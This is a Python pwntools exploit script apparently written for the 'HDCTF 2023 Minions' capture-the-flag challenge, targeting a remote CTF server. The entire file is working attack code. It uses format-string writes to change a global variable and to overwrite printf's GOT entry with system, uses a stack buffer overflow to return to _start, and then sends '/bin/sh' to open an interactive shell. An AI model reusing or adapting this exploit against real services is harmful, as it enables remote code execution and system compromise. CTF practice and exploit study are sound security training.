from LibcSearcher import *
from pwn import *
context(os = 'linux', arch = 'amd64', log_level = 'debug')
p = remote("node5.anna.nssctf.cn", 21905)
elf = ELF(r"E:\ctf\pwn\[HDCTF 2023]Minions\minions1")

# _start	.text	0000000000400610	0000002A	00000000		.	.	.	.	.	.	.	T	.	.
start_add = 0x400610
p.recvuntil(b'you name?\n\n')
payload = fmtstr_payload(6, {0x6010A0: 0x66})
p.send(payload)

p.recvuntil(b'you\n')
p1 = b'a' * (0x38) + p64(start_add)
p.send(p1)
p.sendafter(b"That's great.Do you like Minions?\n",b'a')

payload = fmtstr_payload(6, {elf.got['printf']: elf.plt['system']})
p.sendafter(b'name?\n\n',payload)

p.recvuntil(b'you\n')
p.send(p1)
p.sendlineafter(b"Minions?\n", b'a' * 0x8)

p.recvuntil(b'you name?\n\n')
p.send(b'/bin/sh\x00')

p.interactive()